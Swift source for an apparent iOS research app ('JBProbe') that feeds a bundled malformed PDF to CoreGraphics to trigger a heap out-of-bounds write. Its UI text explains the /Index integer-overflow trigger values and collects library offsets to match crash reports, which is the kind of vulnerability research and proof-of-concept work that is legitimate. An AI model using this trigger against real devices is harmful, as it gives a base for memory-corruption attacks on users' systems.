//
//  PDFProbe.swift
//  JBProbe - CoreGraphics PDF xref /Index route (REPORT.md §12.8)
//
//  Four actions:
//    1. resolve the bundled xref_oob.pdf and copy it into tmp
//    2. CGPDFDocumentCreateWithURL + page count + page 1 + draw
//    3. the same bytes through CGDataProvider (skips URL/stat handling)
//    4. environment report: CoreGraphics uuid / __TEXT vmaddr / window offsets,
//       which is what makes a collected .ips attributable to the static analysis
//
//  The sample is 256 bytes and the vulnerable sizing happens at document
//  creation, so a crash is immediate: the process dies before the in-app log can
//  be exported. Every stage is fsync'd into a step journal first - read it after
//  relaunch to learn which stage died.
//
//  No private API: CoreGraphics / CoreFoundation are reached from C through
//  dlopen + dlsym on public symbols (see pdfprobe.c).
//
import SwiftUI
import Foundation

struct PDFProbeSection: View {
    /// Shared log sink - always called on the main thread.
    let emit: (String) -> Void

    private static let resource = "xref_oob"

    @State private var pdfPath = ""
    @State private var busy = false

    private var journalPath: String {
        guard let p = pp_journal_path() else { return "<unavailable>" }
        return String(cString: p)
    }

    var body: some View {
        Section {
            Button("1. Copy bundled \(Self.resource).pdf -> tmp") { copyResource() }
                .disabled(busy)
            Button("2. Parse by URL (CGPDFDocumentCreateWithURL)") { parseURL() }
                .disabled(busy)
            Button("3. Parse by Data (CGDataProvider)") { parseData() }
                .disabled(busy)

            if !pdfPath.isEmpty {
                Text(pdfPath)
                    .font(.system(.caption2, design: .monospaced))
                    .textSelection(.enabled)
            }
            if busy {
                HStack(spacing: 8) {
                    ProgressView()
                    Text("parsing - the app may die here, that is the point")
                        .font(.caption)
                }
            }
        } header: {
            Text("CoreGraphics route (PDF xref /Index)")
        } footer: {
            VStack(alignment: .leading, spacing: 4) {
                Text("The xref stream /Index count is used twice with different arithmetic: the guard divides by 12, the allocation multiplies by 24. count=0xAAAAAAAAAAAAAAB allocates 24 B and the row loop is bounded by count, so row 0 already writes past the end. /W [0 0 0] makes the row byte width zero, so EOF never fires and only zero bytes are written.")
                Text("A crash at stage S1 is the success signal. A clean return means a rejection this analysis did not model - record it as UNSURE, not as a disproof.")
            }
            .font(.caption2)
        }

        Section {
            Button("Environment report (CoreGraphics uuid / offsets)") { envReport() }
                .disabled(busy)
            Button("Read crash journal") { readJournal() }
            Text(journalPath)
                .font(.system(.caption2, design: .monospaced))
                .textSelection(.enabled)
        } header: {
            Text("Diagnostics")
        } footer: {
            Text("Run the environment report FIRST. If the printed ImageIO tile-loop offset is not 0x4e73d4, or the CoreGraphics offsets are negative, this device is not 24A446 and no .ips can be scored against REPORT.md.")
                .font(.caption2)
        }
    }

    // MARK: - actions

    private func copyResource() {
        guard !busy else { return }
        self.busy = true
        self.emit("\n=== PDF 1: bundle -> tmp ===\n")

        DispatchQueue.global(qos: .userInitiated).async {
            var out = [CChar](repeating: 0, count: 4096)
            var line: String

            guard let src = Bundle.main.path(forResource: Self.resource, ofType: "pdf") else {
                DispatchQueue.main.async {
                    self.emit("bundled \(Self.resource).pdf not found - check Copy Bundle Resources\n")
                    self.busy = false
                }
                return
            }
            let rc = src.withCString { s in pp_copy_file_to_tmp(s, &out, out.count) }
            let resolved = String(cString: out)
            if rc == PP_OK {
                line = "copied \(src) -> \(resolved)\n"
            } else {
                line = "copy failed: rc=\(rc) (\(resolved))\n"
            }

            DispatchQueue.main.async {
                if rc == PP_OK { self.pdfPath = resolved }
                self.emit(line)
                self.busy = false
            }
        }
    }

    private func parseURL() {
        var path = pdfPath
        if path.isEmpty {
            path = NSTemporaryDirectory() + Self.resource + ".pdf"
        }
        runParse(title: "PDF 2: parse by URL", path: path) { p in
            var out = [CChar](repeating: 0, count: 8192)
            let rc = p.withCString { cs in pp_try_file(cs, &out, out.count) }
            return (rc, String(cString: out))
        }
    }

    private func parseData() {
        var path = pdfPath
        if path.isEmpty { path = NSTemporaryDirectory() + Self.resource + ".pdf" }
        let p = path

        guard !busy else { return }
        self.busy = true
        self.emit("\n=== PDF 3: parse by Data ===\n")

        DispatchQueue.global(qos: .userInitiated).async {
            guard let data = try? Data(contentsOf: URL(fileURLWithPath: p)) else {
                DispatchQueue.main.async {
                    self.emit("cannot read \(p) - run step 1 first\n")
                    self.busy = false
                }
                return
            }
            var out = [CChar](repeating: 0, count: 8192)
            let rc = data.withUnsafeBytes { raw -> Int32 in
                pp_try_data(raw.baseAddress, raw.count, &out, out.count)
            }
            let text = String(cString: out)

            DispatchQueue.main.async {
                self.emit("bytes sent: \(data.count)\n")
                self.emit(text.hasSuffix("\n") ? text : text + "\n")
                self.emit("rc = \(rc)\n")
                self.busy = false
            }
        }
    }

    private func envReport() {
        guard !busy else { return }
        var out = [CChar](repeating: 0, count: 8192)
        let rc = pp_env(&out, out.count)
        self.emit("\n=== CoreGraphics environment (rc=\(rc)) ===\n")
        self.emit(String(cString: out))
    }

    private func readJournal() {
        let p = journalPath
        self.emit("\n=== crash journal: \(p) ===\n")
        if let text = try? String(contentsOfFile: p, encoding: .utf8) {
            let tail = text.count > 24_000 ? String(text.suffix(24_000)) : text
            self.emit(tail.hasSuffix("\n") ? tail : tail + "\n")
        } else {
            self.emit("(empty or unreadable - no parse has run since this tmp dir was created)\n")
        }
    }

    // MARK: - queue plumbing

    private func runParse(title: String,
                          path: String,
                          _ body: @escaping (String) -> (Int32, String)) {
        guard !busy else { return }
        self.busy = true
        self.emit("\n=== \(title) ===\n")
        self.emit("path: \(path)\n")

        DispatchQueue.global(qos: .userInitiated).async {
            let (rc, text) = body(path)
            DispatchQueue.main.async {
                self.emit(text.hasSuffix("\n") ? text : text + "\n")
                self.emit("rc = \(rc)\n")
                self.busy = false
            }
        }
    }
}
